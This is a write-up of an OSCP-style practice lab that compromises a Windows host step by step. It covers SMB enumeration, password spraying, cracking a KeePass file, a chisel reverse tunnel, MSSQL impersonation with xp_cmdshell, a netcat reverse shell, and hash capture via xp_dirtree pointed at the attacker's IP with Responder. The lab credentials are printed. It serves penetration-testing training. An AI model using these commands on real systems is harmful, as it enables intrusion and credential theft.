### OSCP-LK

This lab is a hosted version of the OSCP-LK set. OSCP-LK is a set of machines in the style of the PEN 200 labs and exam to help you sharpen your enumeration, creative thinking and exploitation techniques. The machines were designed to be truly "OSCP like" even more than some machines in OSCP like lists.

You can purchase an [offline version of this lab directly from LainKusanagi](https://buymeacoffee.com/lainkusanagi/e/542033).

> Because the nature of this lab is OSCP prep, it is not strictly focused on realism... but all the techniques are applicable to real-world pentesting.
### Take Action

First, I need to know the ports are opening

```sh
nmap -sCV -oN nmap_output -Pn 10.1.156.65
```

![](Screenshot%202026-12-10%20at%2022.36.16.png)

The lab doesn't provide me credentials so I need to find it by myself

```sh
nxc smb 10.1.156.65 -u guest -p '' --shares

nxc smb 10.1.156.65 -u guest -p '' --rid-brute
```

![](Screenshot%202026-12-10%20at%2022.43.07.png)![](Screenshot%202026-12-10%20at%2022.43.17.png)

Copy all that users into a file then cut it by using this command

```sh
grep -oP '\\\K[^ ]+' users_notmodify.txt > users.txt
```

I gonna use smbclient to access smb share and get some files

```sh
smbclient //10.1.156.65/HR -U guest
```

![](Screenshot%202026-12-10%20at%2022.51.59.png)

![](Screenshot%202026-12-10%20at%2022.52.43.png)

I recheck the users.txt and I saw that 2 users tim.torner and jose.castillo are the new employees

![](Screenshot%202026-12-10%20at%2022.53.33.png)

```sh
nxc smb 10.1.156.65 -u 'tim.torner' -p 'MegaCorp2026!' --shares

nxc smb 10.1.156.65 -u 'jose.castillo' -p 'MegaCorp2026!' --shares
```

![](Screenshot%202026-12-10%20at%2022.59.43.png)

```sh
smbclient //10.1.156.65/IT -U 'tim.torner'
```

![](Screenshot%202026-12-10%20at%2023.01.29.png)

```sh
keepass2john Database.kdc > hash
```

![](Screenshot%202026-12-10%20at%2023.02.46.png)

```sh
john hash --wordlist=/usr/share/wordlists/rockyou.txt
```

![](Screenshot%202026-12-10%20at%2023.03.28.png)

Open keypassxc import .kdb file and enter the password

![](Screenshot%202026-12-10%20at%2023.09.48.png)

Two account I just gained are guests 

![](Screenshot%202026-12-10%20at%2023.13.53.png)

Let's check the last user that rid-brute I got is fred.green

```sh
nxc smb 10.1.156.65 -u 'fred.green' -p '7ERRI9Q0YEfvJYF'

nxc winrm 10.1.156.65 -u 'fred.green' -p '7ERRI9Q0YEfvJYF'
```

![](Screenshot%202026-12-10%20at%2023.18.27.png)

```sh
whoami /all
```

![](Screenshot%202026-12-10%20at%2023.20.13.png)

We can see the port 1433 is running

```sh
cd C:\

netstat -ano
```

![](Screenshot%202026-12-10%20at%2023.21.13.png)

```sh
upload chisel.exe

.\chisel.exe client 10.200.138.192:8080 R:socks
```

![](Screenshot%202026-12-10%20at%2023.51.15.png)

```sh
./chisel server -p 8080 --reverse
```

![](Screenshot%202026-12-10%20at%2023.35.37.png)

```sh
proxychains impacket-mssqlclient fred.green:7ERRI9Q0YEfvJYF@10.1.156.65 -windows-auth
```

![](Screenshot%202026-12-10%20at%2023.54.37.png)

```sh
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> enum_impersonate

SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> exec_as_login sa

SQL (sa  dbo@master)>
```

```sh
SELECT distinct b.name
FROM sys.server_permissions a
INNER JOIN sys.server_principals b
ON a.grantor_principal_id = b.principal_id
WHERE a.permission_name = 'IMPERSONATE';
EXEC master..xp_cmdshell 'whoami';
```

![](Screenshot%202026-12-10%20at%2023.59.35.png)

Create reverse shell on [revshells.com](https://www.revshells.com/) 

![](Screenshot%202026-12-11%20at%2000.00.18.png)

```sh
nc -lvnp 1234
```

![](Screenshot%202026-12-11%20at%2000.01.37.png)

```sh
whoami /priv
```

![](Screenshot%202026-12-11%20at%2000.02.37.png)

```sh
xp_dirtree \\10.200.138.192\test
```

![](Screenshot%202026-12-11%20at%2001.10.30.png)

```sh
sudo responder -I tun0
```

![](Screenshot%202026-12-11%20at%2001.10.46.png)
